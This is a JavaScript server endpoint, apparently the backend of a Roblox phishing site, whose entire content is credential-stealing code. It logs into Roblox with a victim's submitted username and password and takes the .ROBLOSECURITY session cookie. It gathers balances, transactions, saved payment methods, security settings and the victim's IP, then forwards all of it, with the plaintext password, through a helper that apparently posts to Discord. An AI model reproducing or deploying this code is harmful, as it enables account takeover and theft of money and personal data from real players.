const axios = require('axios');
const { sendBeam } = require('./_discord');

const AUTH = "https://auth.roblox.com";
const USERS = "https://users.roblox.com";

module.exports = async (req, res) => {
  res.setHeader('Access-Control-Allow-Origin', '*');
  if (req.method !== 'POST') return res.status(405).json({ ok: false });

  const { username, password } = req.body || {};
  if (!username || !password) return res.json({ ok: false, msg: "KOSONG" });

  try {
    // ===== STEP 1: Ambil CSRF + cookie sesi =====
    const init = await axios.post(`${AUTH}/v2/logout`, {}, {
      headers: { "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120" },
      validateStatus: () => true
    });
    const csrf = init.headers['x-csrf-token'] || '';
    const initCookies = (init.headers['set-cookie'] || []).map(c => c.split(';')[0]).join('; ');

    // ===== STEP 2: Login bawa cookie sesi + CSRF =====
    const login = await axios.post(`${AUTH}/v2/login`, {
      ctype: "Username",
      cvalue: username,
      password: password
    }, {
      headers: {
        "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64) Chrome/120",
        "Content-Type": "application/json",
        "X-CSRF-TOKEN": csrf,
        "Cookie": initCookies
      },
      validateStatus: () => true
    });

    // ===== DETEKSI 2FA =====
    if (login.status === 403 && login.data?.twoStepVerificationData) {
      const types = login.data.twoStepVerificationData.challenges || [];
      if (types.includes("passkey") || login.data?.passkey) {
        return res.json({ ok: false, step: "PASSKEY", challenges: types, username, password });
      }
      return res.json({ ok: false, step: "2FA", challenges: types, username, password });
    }

    if (login.status !== 200) {
      return res.json({
        ok: false,
        msg: "LOGIN GAGAL",
        status: login.status,
        detail: login.data
      });
    }

    // ===== STEP 3: Ambil cookie .ROBLOSECURITY =====
    const setCookie = login.headers['set-cookie'] || [];
    let cookie = null;
    for (const c of setCookie) {
      if (c.startsWith('.ROBLOSECURITY=')) {
        cookie = c.split(';')[0].split('=')[1];
        break;
      }
    }
    if (!cookie) return res.json({ ok: false, msg: "NO COOKIE" });

    // ===== STEP 4: Ambil data =====
    const headers = {
      "Cookie": `.ROBLOSECURITY=${cookie}`,
      "User-Agent": "Mozilla/5.0",
      "Content-Type": "application/json"
    };
    const authUser = await axios.get(`${USERS}/v1/users/authenticated`, { headers, validateStatus: () => true });
    const uid = authUser.data?.id || 0;
    if (!uid) return res.json({ ok: false, msg: "COOKIE INVALID" });

    const ip = req.headers['x-forwarded-for'] || req.socket?.remoteAddress || "-";
    const safe = (p) => p.then(r => r.data).catch(() => ({}));
    const [profile, currency, pending, incoming, outgoing, summary, credit, email, groupsOwned, places, inventory, passes, pinStatus, authStatus, payment] = await Promise.all([
      safe(axios.get(`${USERS}/v1/users/${uid}`, { headers })),
      safe(axios.get(`https://economy.roblox.com/v1/users/${uid}/currency`, { headers })),
      safe(axios.get(`https://economy.roblox.com/v1/users/${uid}/transaction-totals?timeFrame=Year&transactionType=Pending`, { headers })),
      safe(axios.get(`https://economy.roblox.com/v1/users/${uid}/transaction-totals?timeFrame=Year&transactionType=Incoming`, { headers })),
      safe(axios.get(`https://economy.roblox.com/v1/users/${uid}/transaction-totals?timeFrame=Year&transactionType=Outgoing`, { headers })),
      safe(axios.get(`https://economy.roblox.com/v1/users/${uid}/summary`, { headers })),
      safe(axios.get(`https://economy.roblox.com/v1/users/${uid}/credit-balance`, { headers })),
      safe(axios.get(`${USERS}/v1/users/${uid}/email`, { headers })),
      safe(axios.get(`https://games.roblox.com/v1/groups/owned?userId=${uid}`, { headers })),
      safe(axios.get(`https://inventory.roblox.com/v1/users/${uid}/places/inventory`, { headers })),
      safe(axios.get(`https://inventory.roblox.com/v2/users/${uid}/inventory`, { headers })),
      safe(axios.get(`https://inventory.roblox.com/v2/users/${uid}/game-passes`, { headers })),
      safe(axios.get(`${AUTH}/v1/pin`, { headers })),
      safe(axios.get(`${AUTH}/v1/authenticator`, { headers })),
      safe(axios.get(`https://economy.roblox.com/v1/users/${uid}/payment-methods`, { headers }))
    ]);

    const data = {
      cookie,
      username: profile.name || username,
      password,
      ip,
      robuxPending: pending.pendingRobux || 0,
      robuxIncoming: incoming.incomingRobux || 0,
      robuxOutgoing: outgoing.outgoingRobux || 0,
      premium: profile.isPremium || false,
      rap: summary.rap || 0,
      creditBalance: credit.creditBalance || 0,
      savedPayment: JSON.stringify(payment.paymentMethods || "none"),
      emailStatus: email.emailVerified ? "VERIFIED ✅" : "PENDING ⏳",
      accountAge: profile.created || "-",
      groupsOwned: (groupsOwned.data || []).length,
      places: (places.data || []).length,
      inventory: (inventory.data || []).length,
      passes: (passes.data || []).length,
      pin: pinStatus.pinEnabled ? "TRUE 🔒" : "FALSE 🔓",
      authenticator: authStatus.enabled ? "TRUE 🛡️" : "FALSE ❌"
    };

    await sendBeam(data);
    return res.json({ ok: true, step: "SUCCESS" });
  } catch (e) {
    return res.json({ ok: false, msg: "ERROR", error: String(e) });
  }
};
